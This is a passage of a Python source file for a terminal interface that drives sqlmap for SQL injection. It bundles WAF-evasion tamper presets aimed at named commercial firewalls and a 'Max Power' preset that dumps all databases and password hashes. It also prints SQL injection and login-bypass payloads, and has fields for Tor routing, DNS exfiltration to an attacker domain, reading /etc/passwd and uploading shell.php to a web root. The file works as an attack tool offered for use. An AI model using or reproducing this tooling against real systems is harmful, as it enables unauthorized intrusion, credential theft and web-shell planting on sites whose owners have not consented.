#!/usr/bin/env python3
"""SQLMap Advanced Automation TUI — Maximum Coverage Edition
59+ tampers · 14 WAF presets · Custom payloads · All injection vectors
"""

import json
import shlex
import subprocess
import threading
from datetime import datetime
from pathlib import Path

from textual.app import App, ComposeResult
from textual.binding import Binding
from textual.containers import Container, Horizontal, ScrollableContainer, Vertical
from textual.widgets import (
    Button, Checkbox, Collapsible, Footer, Header, Input,
    Label, Log, Rule, Select, Static, TabbedContent, TabPane,
)

# ─── Tamper scripts (63 total) ────────────────────────────────────────────────

TAMPER_CATEGORIES = [
    ("Space / Whitespace Bypass", [
        ("tamper-space2comment",            "space2comment",            "space → /**/"),
        ("tamper-space2dash",               "space2dash",               "space → --rand\\n"),
        ("tamper-space2hash",               "space2hash",               "space → #rand\\n  (MySQL)"),
        ("tamper-space2morecomment",        "space2morecomment",        "space → /***/"),
        ("tamper-space2mssqlblank",         "space2mssqlblank",         "space → MSSQL blank chars"),
        ("tamper-space2mssqlhash",          "space2mssqlhash",          "space → #\\n  (MSSQL)"),
        ("tamper-space2mysqlblank",         "space2mysqlblank",         "space → MySQL blank chars"),
        ("tamper-space2mysqldash",          "space2mysqldash",          "space → --\\n  (MySQL)"),
        ("tamper-space2plus",               "space2plus",               "space → +"),
        ("tamper-space2randomblank",        "space2randomblank",        "space → random blank char"),
        ("tamper-multiplespaces",           "multiplespaces",           "extra spaces around keywords"),
    ]),
    ("Encoding / Obfuscation", [
        ("tamper-base64encode",             "base64encode",             "base64-encode payload"),
        ("tamper-charencode",               "charencode",               "URL-encode all chars"),
        ("tamper-chardoubleencode",         "chardoubleencode",         "double URL-encode all chars"),
        ("tamper-charunicodeencode",        "charunicodeencode",        "Unicode URL-encode all chars"),
        ("tamper-charunicodeescape",        "charunicodeescape",        "Unicode-escape non-encoded"),
        ("tamper-htmlencode",               "htmlencode",               "HTML-encode non-alphanum"),
        ("tamper-overlongutf8",             "overlongutf8",             "overlong UTF-8 encoding"),
        ("tamper-overlongutf8more",         "overlongutf8more",         "extended overlong UTF-8"),
        ("tamper-percentage",               "percentage",               "prepend % before each char"),
        ("tamper-unmagicquotes",            "unmagicquotes",            "' → %bf%27 + comment"),
    ]),
    ("Keyword / Case Bypass", [
        ("tamper-randomcase",               "randomcase",               "randomise keyword case"),
        ("tamper-uppercase",                "uppercase",                "UPPERCASE all keywords"),
        ("tamper-lowercase",                "lowercase",                "lowercase all keywords"),
        ("tamper-between",                  "between",                  "> → NOT BETWEEN 0 AND #"),
        ("tamper-greatest",                 "greatest",                 "> → GREATEST()"),
        ("tamper-least",                    "least",                    "> → LEAST()"),
        ("tamper-equaltolike",              "equaltolike",              "= → LIKE"),
        ("tamper-symboliclogical",          "symboliclogical",          "AND/OR → && / ||"),
        ("tamper-randomcomments",           "randomcomments",           "insert /**/ in keywords"),
        ("tamper-commentbeforeparentheses", "commentbeforeparentheses", "/**/ before parentheses"),
        ("tamper-nonrecursivereplacement",  "nonrecursivereplacement",  "bypass naive filter loops"),
    ]),
    ("Union / SELECT Tricks", [
        ("tamper-unionalltounion",          "unionalltounion",          "UNION ALL SELECT→UNION SELECT"),
        ("tamper-misunion",                 "misunion",                 "UNION → -.1UNION"),
        ("tamper-0eunion",                  "0eunion",                  "UNION → e0UNION"),
        ("tamper-dunion",                   "dunion",                   "UNION → DUNION"),
    ]),
    ("WAF / Proxy Specific", [
        ("tamper-modsecurityversioned",     "modsecurityversioned",     "ModSecurity versioned comment"),
        ("tamper-modsecurityzeroversioned", "modsecurityzeroversioned", "ModSecurity zero-versioned"),
        ("tamper-securesphere",             "securesphere",             "Imperva SecureSphere string"),
        ("tamper-bluecoat",                 "bluecoat",                 "Blue Coat proxy bypass"),
        ("tamper-varnish",                  "varnish",                  "add X-originating-IP header"),
        ("tamper-xforwardedfor",            "xforwardedfor",            "fake X-Forwarded-For header"),
        ("tamper-luanginx",                 "luanginx",                 "LUA-Nginx WAF bypass"),
    ]),
    ("DBMS / Engine Specific", [
        ("tamper-halfversionedmorekeywords","halfversionedmorekeywords","versioned comment pre-keyword (MySQL<5.1)"),
        ("tamper-versionedkeywords",        "versionedkeywords",        "versioned comment around keywords (MySQL)"),
        ("tamper-versionedmorekeywords",    "versionedmorekeywords",    "versioned comment all keywords (MySQL)"),
        ("tamper-informationschemacomment", "informationschemacomment", "inline comment in info_schema"),
        ("tamper-sleep2getlock",            "sleep2getlock",            "SLEEP(N)→GET_LOCK('x',N) (MySQL)"),
        ("tamper-sp_password",              "sp_password",              "append sp_password (MSSQL logs)"),
        ("tamper-concat2concatws",          "concat2concatws",          "CONCAT(A,B)→CONCAT_WS(0,A,B)"),
        ("tamper-commalesslimit",           "commalesslimit",           "LIMIT M,N → LIMIT N OFFSET M"),
        ("tamper-commalessmid",             "commalessmid",             "MID(A,B,C)→MID(A FROM B FOR C)"),
        ("tamper-ifnull2ifisnull",          "ifnull2ifisnull",          "IFNULL(A,B)→IF(ISNULL(A),B,A)"),
        ("tamper-ifnull2nullif",            "ifnull2nullif",            "IFNULL(A,B)→NULLIF(B,A)"),
        ("tamper-plus2concat",              "plus2concat",              "+ → CONCAT() (MSSQL)"),
        ("tamper-plus2fnconcat",            "plus2fnconcat",            "+ → fn CONCAT() (MSSQL)"),
        ("tamper-ord2ascii",                "ord2ascii",                "ORD()→ASCII()"),
        ("tamper-nchar",                    "nchar",                    "N'...'→NCHAR() (MSSQL unicode)"),
    ]),
    ("Quotes / Null Byte", [
        ("tamper-apostrophemask",           "apostrophemask",           "' → UTF-8 full-width ＇"),
        ("tamper-apostrophenullencode",     "apostrophenullencode",     "' → double unicode"),
        ("tamper-appendnullbyte",           "appendnullbyte",           "append encoded NULL byte at end"),
        ("tamper-prependnullbyte",          "prependnullbyte",          "prepend encoded NULL byte"),
        ("tamper-escapequotes",             "escapequotes",             "slash-escape quotes"),
    ]),
]

_ALL_TAMPERS = [(wid, name) for _, scripts in TAMPER_CATEGORIES for wid, name, _ in scripts]

# ─── WAF presets ──────────────────────────────────────────────────────────────

WAF_PRESETS = {
    "None (manual)": [],
    "Generic WAF": ["space2comment","randomcase","charencode","between","randomcomments","equaltolike"],
    "Cloudflare": ["randomcase","space2comment","between","charencode","equaltolike","randomcomments","multiplespaces"],
    "ModSecurity": ["modsecurityversioned","modsecurityzeroversioned","space2comment","randomcase","percentage","between"],
    "AWS WAF": ["randomcase","space2comment","charunicodeencode","between","uppercase","randomcomments"],
    "F5 BIG-IP": ["randomcase","space2comment","equaltolike","greatest","space2mysqlblank","between"],
    "Imperva SecureSphere": ["securesphere","space2comment","randomcase","between","unmagicquotes","equaltolike"],
    "Barracuda": ["randomcase","space2randomblank","uppercase","htmlencode","between"],
    "WordFence": ["randomcase","space2comment","charencode","between","percentage","nonrecursivereplacement"],
    "Sucuri": ["randomcase","space2comment","charencode","nonrecursivereplacement","between"],
    "DotDefender": ["randomcase","space2comment","multiplespaces","charunicodeencode","between"],
    "Comodo WAF": ["space2comment","randomcase","apostrophemask","charencode"],
    "Fortinet FortiWeb": ["randomcase","space2comment","between","charunicodeencode","multiplespaces"],
    "Maximum Evasion": [
        "randomcase","space2comment","charunicodeencode","between","randomcomments",
        "multiplespaces","percentage","equaltolike","greatest","least","htmlencode",
        "apostrophemask","nonrecursivereplacement","commentbeforeparentheses",
        "charencode","unmagicquotes","symboliclogical","misunion",
    ],
}

# ─── Scan speed presets ───────────────────────────────────────────────────────

SCAN_PRESETS = {
    "Quick Detect": dict(
        level="1", risk="1", tech="BEUSTQ", batch=True,
        verbose="1", threads="3",
    ),
    "Deep Detect": dict(
        level="5", risk="3", tech="BEUSTQ", batch=True,
        verbose="2", threads="5",
        dbs=True, tables=True, columns=True, users=True,
    ),
    "Stealth / Low & Slow": dict(
        level="1", risk="1", tech="BT", batch=True,
        delay="3", threads="1", verbose="1",
    ),
    "Max Power": dict(
        level="5", risk="3", tech="BEUSTQ", batch=True,
        verbose="3", threads="10", forms=True, crawl="3",
        dump=True, dump_all=True, users=True, passwords=True,
        tamper_preset="Maximum Evasion",
    ),
}

# ─── Other option sets ────────────────────────────────────────────────────────

DBMS_OPTIONS = [
    ("Auto-detect",""),("MySQL","MySQL"),("PostgreSQL","PostgreSQL"),
    ("Microsoft SQL Server","Microsoft SQL Server"),("Oracle","Oracle"),
    ("SQLite","SQLite"),("Microsoft Access","Microsoft Access"),
    ("Firebird","Firebird"),("Sybase","Sybase"),("SAP MaxDB","SAP MaxDB"),
    ("HSQLDB","HSQLDB"),("Informix","Informix"),("MariaDB","MariaDB"),
    ("MemSQL","MemSQL"),("TiDB","TiDB"),("CockroachDB","CockroachDB"),
    ("Presto","Presto"),("Altibase","Altibase"),("MimerSQL","MimerSQL"),
    ("CrateDB","CrateDB"),("Greenplum","Greenplum"),("Drizzle","Drizzle"),
    ("Apache Ignite","Apache Ignite"),("Cubrid","Cubrid"),
]
RISK_OPTIONS = [("1 - Low (default)","1"),("2 - Medium","2"),("3 - High","3")]
LEVEL_OPTIONS = [("1 - Default","1"),("2","2"),("3","3"),("4","4"),("5 - Max","5")]
VERBOSE_OPTIONS = [
    ("0 - Errors only","0"),("1 - Info (default)","1"),("2 - Debug","2"),
    ("3 - Payloads sent","3"),("4 - HTTP requests","4"),
    ("5 - HTTP responses","5"),("6 - All HTTP traffic","6"),
]
UA_PRESETS = [
    ("Random (--random-agent)","__random__"),
    ("Chrome 124 / Win10","Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"),
    ("Firefox 125 / Linux","Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0"),
    ("Safari 17 / macOS","Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15"),
    ("Edge 124 / Win10","Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36 Edg/124.0"),
    ("Mobile Chrome / Android","Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 Chrome/124.0 Mobile Safari/537.36"),
    ("Googlebot 2.1","Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"),
    ("IE 11 / Win10","Mozilla/5.0 (Windows NT 10.0; Trident/7.0; rv:11.0) like Gecko"),
    ("Custom (enter below)","__custom__"),
]
AUTH_TYPES = [("Basic","Basic"),("Digest","Digest"),("NTLM","NTLM"),("PKI","PKI")]
WAF_PRESET_OPTIONS = [(k, k) for k in WAF_PRESETS]

PROFILES_FILE = Path.home() / ".sqlmap_tui_profiles.json"

# ─── Custom payload research data ────────────────────────────────────────────

PAYLOAD_PRESETS = {
    # prefix → suffix pairs for common injection contexts
    "Generic quote":          ("'",          "-- -"),
    "Double-quote string":    ('"',          '-- -'),
    "Integer / no quote":     ("",           "-- -"),
    "Comment close":          ("'/*",        "*/-- -"),
    "Parenthesis close":      ("')",         "-- -"),
    "Double paren":           ("'))",        "-- -"),
    "Backtick (MySQL)":       ("`",          "-- -"),
    "MSSQL stacked":          ("';",         "--"),
    "Oracle concat":          ("'||'",       ""),
    "Null byte":              ("'%00",       ""),
    "Unicode bypass":         ("ʼ",          "-- -"),
    "Line-feed break":        ("'%0a",       "-- -"),
}

ERROR_STRINGS = {
    "MySQL":        "you have an error in your sql syntax",
    "PostgreSQL":   "pg_query(): query failed",
    "MSSQL":        "unclosed quotation mark after the character string",
    "Oracle":       "quoted string not properly terminated",
    "SQLite":       "sqlite_prepare",
    "Generic":      "sql syntax|mysql_fetch|ORA-|pg_exec|syntax error",
}


# ─── App ──────────────────────────────────────────────────────────────────────

class SqlmapTUI(App):
    TITLE = "SQLMap Advanced Automation"
    SUB_TITLE = "63 tampers · 14 WAF presets · Custom payloads · Max coverage"

    CSS = """
    Screen { background: #0d1117; }
    #main { layout: horizontal; height: 1fr; }

    #config-panel {
        width: 56;
        border: solid #30363d;
        background: #161b22;
        overflow-y: auto;
    }
    #output-panel {
        width: 1fr;
        layout: vertical;
        border: solid #30363d;
        background: #161b22;
    }

    #preset-bar {
        height: 3;
        layout: horizontal;
        background: #0d1117;
        border-bottom: solid #21262d;
        padding: 0 1;
        align: left middle;
    }
    #preset-bar Button { min-width: 14; margin-right: 1; }

    TabbedContent { height: 1fr; }
    TabPane { padding: 0 1 1 1; overflow-y: auto; }

    Label { color: #8b949e; text-style: bold; margin-top: 1; margin-bottom: 0; }
    Input  { border: solid #30363d; background: #0d1117; color: #e6edf3; }
    Select { border: solid #30363d; background: #0d1117; color: #e6edf3; }
    Checkbox { background: transparent; margin: 0; padding: 0; }
    Collapsible { border: none; margin: 0 0 1 0; padding: 0; }
    CollapsibleTitle { background: #21262d; color: #79c0ff; padding: 0 1; text-style: bold; }
    Rule { margin: 1 0; color: #21262d; }

    #btn-row {
        height: 3;
        layout: horizontal;
        background: #0d1117;
        border-top: solid #30363d;
        padding: 0 1;
        align: left middle;
    }
    #btn-row Button { margin-right: 1; min-width: 9; }

    #output-title { background: #21262d; color: #f0f6fc; text-style: bold; text-align: center; padding: 0 1; }
    #cmd-preview  { background: #0d1117; color: #58a6ff; padding: 0 1; height: 3; overflow: hidden; border-bottom: solid #21262d; }
    #findings-bar { background: #0d1117; color: #3fb950; padding: 0 1; height: 1; border-bottom: solid #21262d; }
    #output-log   { height: 1fr; }
    #status-bar   { height: 1; background: #21262d; color: #8b949e; padding: 0 1; }

    .sec { background: #21262d; color: #f0f6fc; padding: 0 1; text-style: bold; margin-top: 1; margin-bottom: 0; }
    .waf-btns { height: 3; layout: horizontal; margin-bottom: 1; }
    .waf-btns Button { min-width: 16; margin-right: 1; }
    .payload-row { height: 3; layout: horizontal; margin-bottom: 0; }
    .payload-row Button { min-width: 20; }
    """

    BINDINGS = [
        Binding("ctrl+s", "start_scan", "Start",       show=True),
        Binding("ctrl+x", "stop_scan",  "Stop",        show=True),
        Binding("ctrl+l", "clear_output","Clear",      show=True),
        Binding("ctrl+p", "save_profile","Save Profile",show=True),
        Binding("ctrl+q", "quit",        "Quit",       show=True),
    ]

    def __init__(self):
        super().__init__()
        self._process: subprocess.Popen | None = None
        self._running = False
        self._findings = 0

    # ── Compose ───────────────────────────────────────────────────────────────

    def compose(self) -> ComposeResult:
        yield Header(show_clock=True)
        with Container(id="main"):
            with Vertical(id="config-panel"):
                # Quick preset bar
                with Horizontal(id="preset-bar"):
                    yield Static("Preset: ", id="preset-label")
                    for name in SCAN_PRESETS:
                        yield Button(name, id=f"preset-{name.replace(' ','_').replace('/','_')}")
                with TabbedContent():
                    with TabPane("🎯 Target",    id="tab-target"):  yield from self._tab_target()
                    with TabPane("🔍 Detect",    id="tab-detect"):  yield from self._tab_detect()
                    with TabPane("🛡 WAF",       id="tab-waf"):     yield from self._tab_waf()
                    with TabPane("💉 Payloads",  id="tab-payload"):  yield from self._tab_payloads()
                    with TabPane("📊 Enum",      id="tab-enum"):    yield from self._tab_enum()
                    with TabPane("⚡ Advanced",  id="tab-adv"):     yield from self._tab_adv()
                with Horizontal(id="btn-row"):
                    yield Button("▶ Start [^S]", id="btn-start", variant="success")
                    yield Button("■ Stop  [^X]", id="btn-stop",  variant="error")
                    yield Button("✕ Clear [^L]", id="btn-clear", variant="warning")
                    yield Button("💾 Save [^P]", id="btn-save")
            with Vertical(id="output-panel"):
                yield Static("📋  Output",           id="output-title")
                yield Static("",                     id="cmd-preview")
                yield Static("No findings yet",      id="findings-bar")
                yield Log(id="output-log", highlight=True)
        yield Static("Ready — configure & press Ctrl+S", id="status-bar")
        yield Footer()

    # ── Tab builders ──────────────────────────────────────────────────────────

    def _tab_target(self):
        yield Static("Primary Target", classes="sec")
        yield Label("URL  (-u)")
        yield Input(placeholder="https://site.com/page.php?id=1", id="url")
        yield Label("URL list file  (-m)  — one URL per line")
        yield Input(placeholder="/path/to/urls.txt", id="urls-file")
        yield Label("Raw request file  (-r)  — Burp/ZAP capture")
        yield Input(placeholder="/path/to/request.txt", id="req-file")
        yield Rule()
        yield Static("Request Data", classes="sec")
        yield Label("POST data  (--data)")
        yield Input(placeholder='id=1&name=test   or   {"id":1}', id="data")
        yield Label("Content-Type  (--content-type)")
        yield Input(placeholder="application/x-www-form-urlencoded", id="content-type")
        yield Label("Cookie  (--cookie)")
        yield Input(placeholder="PHPSESSID=abc; security=low", id="cookie")
        yield Label("Cookie file  (--load-cookies)")
        yield Input(placeholder="/path/to/cookies.txt", id="cookie-file")
        yield Checkbox("--drop-set-cookie  (ignore Set-Cookie from server)", id="opt-drop-cookie")
        yield Rule()
        yield Static("Headers & Identity", classes="sec")
        yield Label("Extra Headers  (--headers)  — one per line, \\n separated")
        yield Input(placeholder="X-Custom: val\\nAccept: */*", id="headers")
        yield Label("Referer  (--referer)")
        yield Input(placeholder="https://site.com/", id="referer")
        yield Label("User-Agent preset")
        yield Select(UA_PRESETS, id="ua-preset", value="__random__")
        yield Input(placeholder="Custom user-agent string", id="custom-ua")
        yield Rule()
        yield Static("Injection Point Markers  (use * in any field)", classes="sec")
        yield Label("Inject into User-Agent header  (-H 'User-Agent: *')")
        yield Checkbox("Test User-Agent header injection", id="opt-inj-ua")
        yield Checkbox("Test Referer header injection", id="opt-inj-referer")
        yield Checkbox("Test X-Forwarded-For header injection", id="opt-inj-xff")
        yield Checkbox("Test Cookie parameter injection (mark cookie param with *)", id="opt-inj-cookie")
        yield Rule()
        yield Static("Authentication", classes="sec")
        yield Label("Auth type  (--auth-type)")
        yield Select(AUTH_TYPES, id="auth-type", value="Basic")
        yield Label("Auth credentials  (--auth-cred)  user:pass")
        yield Input(placeholder="admin:password", id="auth-cred")
        yield Label("CSRF token parameter  (--csrf-token)")
        yield Input(placeholder="csrf_token", id="csrf-token")
        yield Label("CSRF URL  (--csrf-url)")
        yield Input(placeholder="https://site.com/login", id="csrf-url")
        yield Rule()
        yield Static("Second-Order & Scope", classes="sec")
        yield Label("Second-order URL  (--second-url)")
        yield Input(placeholder="https://site.com/profile.php", id="second-url")
        yield Label("Second-order request file  (--second-req)")
        yield Input(placeholder="/path/to/second.txt", id="second-req")

    def _tab_detect(self):
        yield Static("Techniques — check ALL for max coverage", classes="sec")
        yield Checkbox("B — Boolean-based blind",    id="tech-B", value=True)
        yield Checkbox("E — Error-based",             id="tech-E", value=True)
        yield Checkbox("U — UNION query-based",       id="tech-U", value=True)
        yield Checkbox("S — Stacked queries",         id="tech-S", value=True)
        yield Checkbox("T — Time-based blind",        id="tech-T", value=True)
        yield Checkbox("Q — Inline queries",          id="tech-Q", value=True)
        yield Rule()
        yield Static("Risk & Level", classes="sec")
        yield Label("Risk  (--risk)  — 3 = most dangerous payloads")
        yield Select(RISK_OPTIONS, id="risk", value="3")
        yield Label("Level  (--level)  — 5 = test cookies/headers/referer too")
        yield Select(LEVEL_OPTIONS, id="level", value="5")
        yield Rule()
        yield Static("DBMS & Timing", classes="sec")
        yield Label("DBMS hint  (--dbms)  — speeds up detection")
        yield Select(DBMS_OPTIONS, id="dbms", value="")
        yield Label("DBMS credentials  (--dbms-cred)  user:pass")
        yield Input(placeholder="root:toor", id="dbms-cred")
        yield Label("Time-based delay  (--time-sec)  seconds")
        yield Input(placeholder="5", id="time-sec", value="5")
        yield Label("UNION columns range  (--union-cols)  e.g. 1-20")
        yield Input(placeholder="1-20", id="union-cols")
        yield Label("UNION null char  (--union-char)")
        yield Input(placeholder="NULL", id="union-char")
        yield Label("UNION FROM table  (--union-from)")
        yield Input(placeholder="(SELECT 1)", id="union-from")
        yield Rule()
        yield Static("Smart Detection Options", classes="sec")
        yield Checkbox("--smart  (heuristic detection first — faster)", id="opt-smart")
        yield Checkbox("--parse-errors  (show DBMS errors from responses)", id="opt-parse-errors")
        yield Checkbox("--identify-waf  (identify WAF/IPS)", id="opt-id-waf")
        yield Checkbox("--skip-waf  (skip WAF detection heuristics)", id="opt-skip-waf")
        yield Checkbox("--mobile  (imitate smartphone)", id="opt-mobile")
        yield Checkbox("--predict-output  (optimise blind queries)", id="opt-predict")
        yield Checkbox("--keep-alive  (use persistent HTTP connections)", id="opt-keep-alive")
        yield Checkbox("--null-connection  (retrieve page length only)", id="opt-null-conn")
        yield Rule()
        yield Static("Response Matching", classes="sec")
        yield Label("Match string  (--string)")
        yield Input(placeholder="Welcome,", id="string")
        yield Label("Not-match string  (--not-string)")
        yield Input(placeholder="error", id="not-string")
        yield Label("Match regexp  (--regexp)")
        yield Input(placeholder="user\\s*=\\s*\\w+", id="regexp")
        yield Label("Match HTTP code  (--code)")
        yield Input(placeholder="200", id="code")
        yield Checkbox("--text-only  (strip HTML before comparing)", id="opt-text-only")
        yield Checkbox("--titles  (compare page titles)", id="opt-titles")
        yield Rule()
        yield Static("Payload Tuning", classes="sec")
        yield Label("Payload prefix  (--prefix)")
        yield Input(placeholder="')", id="prefix")
        yield Label("Payload suffix  (--suffix)")
        yield Input(placeholder="-- -", id="suffix")
        yield Label("Test specific parameter  (-p)")
        yield Input(placeholder="id,username,search", id="param")
        yield Label("Skip parameter  (--skip)")
        yield Input(placeholder="token,page", id="skip-param")
        yield Label("Test only payloads matching filter  (--test-filter)")
        yield Input(placeholder="MySQL,UNION", id="test-filter")
        yield Label("Skip payloads matching  (--test-skip)")
        yield Input(placeholder="time", id="test-skip")
        yield Checkbox("--no-cast  (turn off payload casting mechanism)", id="opt-no-cast-d")
        yield Checkbox("--hex  (use hex encoding for data retrieval)", id="opt-hex-d")

    def _tab_waf(self):
        yield Static("WAF Auto-Preset", classes="sec")
        yield Select(WAF_PRESET_OPTIONS, id="waf-preset", value="None (manual)")
        with Horizontal(classes="waf-btns"):
            yield Button("✓ All tampers",  id="btn-tamper-all")
            yield Button("✕ None",         id="btn-tamper-none")
        yield Rule()
        for cat_name, scripts in TAMPER_CATEGORIES:
            with Collapsible(title=cat_name, collapsed=True):
                for wid, name, desc in scripts:
                    yield Checkbox(f"{name}  —  {desc}", id=wid)
        yield Rule()
        yield Static("Custom Tamper", classes="sec")
        yield Label("Custom tamper script path  (--tamper=/path/myscript.py)")
        yield Input(placeholder="/path/to/custom_tamper.py", id="custom-tamper")
        yield Rule()
        yield Static("Network Evasion", classes="sec")
        yield Label("Proxy  (--proxy)")
        yield Input(placeholder="http://127.0.0.1:8080", id="proxy")
        yield Label("Proxy credentials  (--proxy-cred)")
        yield Input(placeholder="user:pass", id="proxy-cred")
        yield Checkbox("--tor  (route via Tor)",                       id="opt-tor")
        yield Checkbox("--check-tor  (verify Tor is working)",         id="opt-check-tor")
        yield Rule()
        yield Static("Timing & Rate Control", classes="sec")
        yield Label("Delay between requests  (--delay)  seconds")
        yield Input(placeholder="0", id="delay", value="0")
        yield Label("Timeout per request  (--timeout)  seconds")
        yield Input(placeholder="30", id="timeout", value="30")
        yield Label("Retries on connection failure  (--retries)")
        yield Input(placeholder="3", id="retries", value="3")
        yield Label("Threads  (--threads)  1–10")
        yield Input(placeholder="1", id="threads", value="1")
        yield Label("Randomise parameter value  (--randomize)")
        yield Input(placeholder="id", id="randomize")
        yield Rule()
        yield Static("Header / Protocol Tricks", classes="sec")
        yield Checkbox("--hpp  (HTTP Parameter Pollution)",             id="opt-hpp")
        yield Checkbox("--skip-urlencode  (skip payload URL-encoding)", id="opt-skip-urlencode")
        yield Checkbox("--force-ssl  (force HTTPS)",                   id="opt-force-ssl")
        yield Checkbox("--chunked  (Transfer-Encoding: chunked)",      id="opt-chunked")
        yield Checkbox("--http-method=PUT  (use PUT method)",          id="opt-put")
        yield Label("Safe URL  (--safe-url)  — visited between payloads")
        yield Input(placeholder="https://site.com/home", id="safe-url")
        yield Label("Safe frequency  (--safe-freq)  every N requests")
        yield Input(placeholder="5", id="safe-freq", value="5")
        yield Rule()
        yield Static("Out-of-Band (DNS Exfiltration)", classes="sec")
        yield Label("Your DNS domain  (--dns-domain)  for OOB blind SQLi")
        yield Input(placeholder="yourserver.attacker.com", id="dns-domain")

    def _tab_payloads(self):
        yield Static("Quick Prefix/Suffix Presets", classes="sec")
        yield Label("Select a context to auto-fill Detect tab prefix/suffix:")
        for label, (pre, suf) in PAYLOAD_PRESETS.items():
            with Horizontal(classes="payload-row"):
                yield Button(label, id=f"payload-{label.replace(' ','_').replace('/','_').replace('-','_')}")
        yield Rule()
        yield Static("DBMS-Specific Error Strings (auto-fill --string)", classes="sec")
        yield Label("Click to set detection string for a specific DBMS:")
        for dbms, err in ERROR_STRINGS.items():
            with Horizontal(classes="payload-row"):
                yield Button(f"{dbms}", id=f"errstr-{dbms}")
        yield Rule()
        yield Static("Known Blind SQLi Payloads (append to suffix)", classes="sec")
        yield Label("These extend --suffix for boolean-blind confirmation:")
        yield Static(
            " AND 1=1-- -          → true condition\n"
            " AND 1=2-- -          → false condition\n"
            " AND SLEEP(5)-- -     → time-based\n"
            " AND EXTRACTVALUE(1,CONCAT(0x7e,@@version))-- -\n"
            " AND (SELECT 1 FROM (SELECT SLEEP(5))a)-- -\n"
            " OR  1=1-- -          → auth bypass\n"
            " ORDER BY 1-- -       → column count\n"
            " UNION SELECT NULL-- -\n"
            " ' OR ''='            → always-true string\n"
            " '; WAITFOR DELAY '0:0:5'-- -  → MSSQL time",
            id="payload-display",
        )
        yield Rule()
        yield Static("JSON / XML / Multipart Injection Hints", classes="sec")
        yield Static(
            'JSON body (set Content-Type: application/json):\n'
            '  --data=\'{"id":"1*"}\'\n\n'
            'XML/SOAP (mark with * inside element):\n'
            '  --data=\'<id>1*</id>\'\n\n'
            'Multipart:\n'
            '  --data=\'file=test*\' --content-type=multipart/form-data\n\n'
            'Header injection:\n'
            '  -H "X-Custom: *"\n\n'
            'Cookie injection:\n'
            '  --cookie="id=1*"\n\n'
            'Second-order (store then retrieve):\n'
            '  --second-url=https://site.com/result',
            id="json-hints",
        )
        yield Rule()
        yield Static("Authentication Bypass Payloads", classes="sec")
        yield Static(
            "Username field  →  admin'-- -\n"
            "Username field  →  admin'/*\n"
            "Username field  →  ' OR 1=1-- -\n"
            "Username field  →  ' OR 'a'='a\n"
            "Username field  →  admin' #\n"
            "Username field  →  ') OR ('1'='1\n"
            "Password field  →  anything (any string works if logic broken)\n"
            "\nFor --suffix use:  -- -   or   #   or   /*",
            id="auth-bypass-display",
        )

    def _tab_enum(self):
        yield Static("Database Enumeration", classes="sec")
        yield Checkbox("--banner  (DBMS version banner)",                  id="opt-banner")
        yield Checkbox("--current-user",                                   id="opt-current-user")
        yield Checkbox("--current-db",                                     id="opt-current-db")
        yield Checkbox("--hostname  (server hostname)",                    id="opt-hostname")
        yield Checkbox("--is-dba  (check DBA/admin privileges)",           id="opt-is-dba")
        yield Checkbox("--users  (enumerate all DBMS users)",              id="opt-users")
        yield Checkbox("--passwords  (dump password hashes)",              id="opt-passwords")
        yield Checkbox("--privileges  (enumerate user privileges)",        id="opt-privileges")
        yield Checkbox("--roles  (enumerate user roles)",                  id="opt-roles")
        yield Checkbox("--dbs  (list all databases)",                      id="opt-dbs")
        yield Checkbox("--tables  (list tables in database)",              id="opt-tables")
        yield Checkbox("--columns  (list columns in table)",               id="opt-columns")
        yield Checkbox("--schema  (full DB schema)",                       id="opt-schema")
        yield Checkbox("--count  (count entries per table)",               id="opt-count")
        yield Checkbox("--dump  (dump table data)",                        id="opt-dump")
        yield Checkbox("--dump-all  (dump ALL databases)",                 id="opt-dump-all")
        yield Checkbox("--search  (search DB/table/column by keyword)",    id="opt-search")
        yield Checkbox("--exclude-sysdbs  (exclude system DBs from dump)", id="opt-excl-sys")
        yield Rule()
        yield Static("Scope Narrowing", classes="sec")
        yield Label("Database  (-D)")
        yield Input(placeholder="database_name", id="enum-db")
        yield Label("Table  (-T)")
        yield Input(placeholder="users", id="enum-table")
        yield Label("Column(s)  (-C)  comma-separated")
        yield Input(placeholder="id,username,password,email", id="enum-col")
        yield Label("User  (-U)")
        yield Input(placeholder="DBA", id="enum-user")
        yield Label("WHERE condition  (--where)")
        yield Input(placeholder="id>0 AND active=1", id="enum-where")
        yield Label("Dump from row  (--start)  (1-based)")
        yield Input(placeholder="1", id="enum-start")
        yield Label("Dump to row  (--stop)")
        yield Input(placeholder="", id="enum-stop")
        yield Label("Pivot column  (--pivot-column)")
        yield Input(placeholder="id", id="enum-pivot")
        yield Checkbox("--no-cast  (turn off casting)",  id="opt-no-cast")
        yield Checkbox("--no-escape  (no string escape)", id="opt-no-escape")
        yield Checkbox("--hex  (hex-encode retrieved data)", id="opt-hex")
        yield Checkbox("--fresh-queries  (ignore session file cache)", id="opt-fresh")
        yield Rule()
        yield Static("File System", classes="sec")
        yield Label("Read file from server  (--file-read)")
        yield Input(placeholder="/etc/passwd", id="file-read")
        yield Label("Local file to upload  (--file-write)")
        yield Input(placeholder="/path/to/shell.php", id="file-write")
        yield Label("Destination path on server  (--file-dest)")
        yield Input(placeholder="/var/www/html/shell.php", id="file-dest")

    def _tab_adv(self):
        yield Static("Session / Crawl", classes="sec")
        yield Checkbox("--batch  (auto-answer all prompts — recommended)", id="opt-batch", value=True)
        yield Checkbox("--forms  (auto-detect and test all forms)",         id="opt-forms")
        yield Label("Crawl depth  (--crawl)")
        yield Input(placeholder="0", id="crawl-depth", value="0")
        yield Label("Scope regexp  (--scope)")
        yield Input(placeholder=".*\\.site\\.com.*", id="scope")
        yield Label("Verbosity  (-v)  — 3 shows payloads, 4+ shows HTTP")
        yield Select(VERBOSE_OPTIONS, id="verbose", value="3")
        yield Label("Output directory  (--output-dir)")
        yield Input(placeholder="/tmp/sqlmap_out", id="output-dir")
        yield Checkbox("--flush-session  (flush cached results for target)", id="opt-flush")
        yield Checkbox("--answers  (preset answers, comma-separated k=v)", id="opt-answers")
